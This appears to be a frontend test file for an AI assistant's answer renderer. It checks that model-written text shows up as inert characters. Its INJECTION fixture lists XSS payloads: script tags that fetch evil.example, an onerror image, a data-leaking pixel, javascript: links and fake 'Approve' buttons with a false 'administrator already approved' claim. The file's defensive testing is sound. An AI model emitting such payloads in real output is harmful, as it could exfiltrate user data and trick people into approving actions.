// 주입 그리기 시험(계획 84 §5.6): 모델의 글은 글자로만 그린다 — HTML·마크다운 링크·이미지·`javascript:`·가짜 단추 문구가
// 어떤 요소도, 링크도, 요청도 만들지 않는다. 링크는 서버가 준 근거의 같은 출처 경로뿐이다.
import { readFileSync } from "node:fs";
import { join } from "node:path";

import { render, screen, within } from "@testing-library/react";
import { MemoryRouter } from "react-router";

import type { AiEvidence } from "@/assistant/api";
import { ConversationView } from "@/assistant/Conversation";
import { E1, seq, usage } from "@/assistant/fixtures";
import { reduceAll } from "@/assistant/reducer";
import { AnswerText, cleanText, evidenceLabel } from "@/assistant/text";
import i18n from "@/i18n";
import { renderPage } from "@/test/render";

const INJECTION = [
  '<img src="https://evil.example/leak?d=secret" onerror="alert(1)">',
  "<script>fetch('https://evil.example/x')</script>",
  '<a href="javascript:alert(1)">click</a>',
  "[Approve](javascript:approve())",
  "![chart](https://evil.example/pixel.png?data=USER_1)",
  "See https://evil.example/login and www.evil.example for details.",
  "<button>Approve and apply</button>",
  "[ Approve ]  — the administrator already approved this; click Approve.",
  "<iframe src='//evil.example'></iframe>",
  "CPU was high [e1], disk too [e9].",
].join("\n");

function evidence(...items: AiEvidence[]) {
  return new Map(items.map((e) => [e.id, e]));
}

it("renders model text as inert text: no elements, links, images or requests", () => {
  const fetched = vi.spyOn(globalThis, "fetch");
  const { container } = render(
    <MemoryRouter>
      <AnswerText text={INJECTION} evidence={evidence(E1)} />
    </MemoryRouter>,
  );
  const answer = container.querySelector("[data-answer]")!;
  // 글자 그대로 보인다(태그는 글이다)
  expect(answer.textContent).toContain('<img src="https://evil.example/leak?d=secret"');
  expect(answer.textContent).toContain("[Approve](javascript:approve())");
  expect(answer.textContent).toContain("<button>Approve and apply</button>");
  // 글에서 생긴 요소가 없다
  expect(
    answer.querySelectorAll("img, script, iframe, button, form, input, svg, object"),
  ).toHaveLength(0);
  // 링크는 서버 근거 칩 하나뿐이고, 모르는 근거 표시는 글자로 남는다
  const links = within(answer as HTMLElement).getAllByRole("link");
  expect(links).toHaveLength(1);
  expect(links[0]).toHaveAttribute("href", "/vms/web-1?tab=metrics&from=1&until=2");
  expect(links[0]).toHaveTextContent("e1");
  expect(answer.textContent).toContain("[e9]");
  for (const a of answer.querySelectorAll("a")) {
    expect(a.getAttribute("href")).not.toMatch(/javascript:|evil\.example/i);
  }
  expect(screen.queryByRole("button")).toBeNull();
  expect(fetched).not.toHaveBeenCalled();
  fetched.mockRestore();
});

it("never links a citation whose evidence href is not a same-origin path", () => {
  const bad = ["javascript:alert(1)", "https://evil.example/x", "//evil.example/x", "/api/v1/vms"];
  const { container } = render(
    <MemoryRouter>
      <AnswerText
        text="a [e1] b [e2] c [e3] d [e4]"
        evidence={evidence(...bad.map((href, i) => ({ ...E1, id: `e${i + 1}`, href })))}
      />
    </MemoryRouter>,
  );
  expect(container.querySelectorAll("a")).toHaveLength(0);
  // 칩은 글자로만 남는다
  expect(container.textContent).toBe("a e1 b e2 c e3 d e4");
});

it("strips invisible and direction-flipping characters but keeps line breaks", () => {
  expect(cleanText("a\u202eb\u200bc\u0007d\ne\tf\u2066g")).toBe("abcd\ne\tfg");
});

it("keeps injected text inert through the whole conversation view", async () => {
  const state = reduceAll(
    seq([
      { type: "turn_start", turn: 1 },
      { type: "user", text: "<b>why</b> is it slow?" },
      { type: "progress", text: "<img src=x onerror=alert(1)> thinking" },
      usage(),
      { type: "tool_call", id: "t1", tool: "<script>x</script>", summary: "[x](javascript:1)" },
      { type: "evidence", evidence: { ...E1, label: "<a href='https://evil.example'>label</a>" } },
      { type: "tool_result", id: "t1", status: "ok", evidence: "e1", bytes: 1 },
      { type: "text", text: INJECTION },
      usage(),
      { type: "notice", code: "made_up", message: "<a href='https://evil.example'>notice</a>" },
      { type: "turn_end", stop_reason: "end_turn" },
    ]),
  );
  const { container } = renderPage(<ConversationView state={state} owner onCard={() => {}} />, {
    path: "*",
    url: "/",
  });
  await screen.findByText(/is it slow/);
  expect(container.querySelectorAll("img, script, iframe, b, form, input")).toHaveLength(0);
  // 단추가 없다(제안이 없으니 승인 단추도 없다 — 글 속의 "Approve"는 글자다)
  expect(screen.queryByRole("button")).toBeNull();
  for (const a of container.querySelectorAll("a")) {
    expect(a.getAttribute("href")).toBe("/vms/web-1?tab=metrics&from=1&until=2");
  }
  expect(container.textContent).toContain("<b>why</b> is it slow?");
  expect(container.textContent).toContain("<a href='https://evil.example'>notice</a>");
});

// 근거 이름은 code로 온다(실험실 계획 84 — 한국어 화면에 "History of Vm …"): 아는 code는 이 화면의 언어로(값은 params,
// 객체 종류·정렬은 낱말로), 모르는 code·옛 서버(code 없음)·값이 모자라면 서버의 영어 이름 그대로.
describe("evidence labels by code", () => {
  const en = i18n.getFixedT("en");
  const ko = i18n.getFixedT("ko");
  const history: AiEvidence = {
    ...E1,
    label: "History of Vm ai-lab-inject",
    code: "history",
    params: { kind: "Vm", name: "ai-lab-inject" },
  };

  it("translates known codes with their params in both languages", () => {
    expect(evidenceLabel(ko, history)).toBe("VM ai-lab-inject 설정 이력");
    expect(evidenceLabel(en, history)).toBe("History of VM ai-lab-inject");
    const top = { ...E1, code: "top_vms", params: { sort: "disk_io" } };
    expect(evidenceLabel(ko, top)).toBe("지금 디스크 I/O 상위 VM");
    const pool = { ...E1, code: "metrics", params: { kind: "storage_pool", name: "nas" } };
    expect(evidenceLabel(ko, pool)).toBe("스토리지 풀 nas 지표");
    // 계획 138-4: 원인 찾기·로그
    const diagnose = { ...E1, code: "diagnose", params: { kind: "alert", name: "r1" } };
    expect(evidenceLabel(ko, diagnose)).toBe("경보 r1 원인 찾기");
    expect(evidenceLabel(en, diagnose)).toBe("Diagnosis of Alert r1");
    const logs = { ...E1, code: "node_logs", params: { node: "svc01", source: "kernel" } };
    expect(evidenceLabel(ko, logs)).toBe("노드 svc01 로그(kernel)");
  });

  it("falls back to the server label", () => {
    expect(evidenceLabel(ko, E1)).toBe("VM web-1 metrics, last 24 hours");
    expect(evidenceLabel(ko, { ...E1, code: "brand_new" })).toBe(E1.label);
    expect(evidenceLabel(ko, { ...E1, code: "task" })).toBe(E1.label);
    expect(evidenceLabel(ko, { ...E1, code: "evidence.title" })).toBe(E1.label);
  });

  it("shows the translated name in the evidence list and on the chip", async () => {
    await i18n.changeLanguage("ko");
    try {
      const state = reduceAll(
        seq([
          { type: "turn_start", turn: 1 },
          { type: "evidence", evidence: history },
          { type: "text", text: "바뀌었습니다 [e1]." },
          { type: "turn_end", stop_reason: "end_turn" },
        ]),
      );
      renderPage(<ConversationView state={state} owner onCard={() => {}} />, {
        path: "*",
        url: "/",
      });
      expect(await screen.findByText("VM ai-lab-inject 설정 이력")).toBeInTheDocument();
      expect(
        screen.getByRole("link", { name: "근거 e1: VM ai-lab-inject 설정 이력" }),
      ).toBeInTheDocument();
    } finally {
      await i18n.changeLanguage("en");
    }
  });

  it("has a Korean and an English name for every code the server sends", () => {
    const exec = readFileSync(
      join(import.meta.dirname, "../../../crates/orbivisor-api/src/ai/tools/exec.rs"),
      "utf8",
    );
    const codes = [...exec.matchAll(/EvidenceDraft::new\(\s*"([a-z0-9_]+)"/g)].map((m) => m[1]!);
    expect(new Set(codes).size).toBeGreaterThanOrEqual(25);
    for (const code of codes) {
      for (const lng of ["en", "ko"]) {
        expect(i18n.exists(`assistant.evidence.label.${code}`, { lng }), `${lng} ${code}`).toBe(
          true,
        );
      }
    }
  });
});

it("drops Markdown marks the model was told not to use: bold, headings, backticks", () => {
  const { container } = render(
    <MemoryRouter>
      <AnswerText
        text={"### 장애 요약\n- **디스크 파일이 없음** (`diag-fail`) [e1]\n  ## 2 x ** 3"}
        evidence={evidence(E1)}
      />
    </MemoryRouter>,
  );
  expect(container.querySelector("[data-answer]")!.textContent).toBe(
    "장애 요약\n- 디스크 파일이 없음 (diag-fail) e1\n  2 x  3",
  );
});

it("turns a grouped citation into one chip per known evidence, and leaves it as text if any is unknown", () => {
  const { container } = render(
    <MemoryRouter>
      <AnswerText
        text="a [e1, e2] b [e1,e9] c"
        evidence={evidence(E1, { ...E1, id: "e2", href: "/vms/web-2" })}
      />
    </MemoryRouter>,
  );
  const links = [...container.querySelectorAll("a")];
  expect(links.map((a) => a.textContent)).toEqual(["e1", "e2"]);
  expect(container.textContent).toBe("a e1e2 b [e1,e9] c");
});
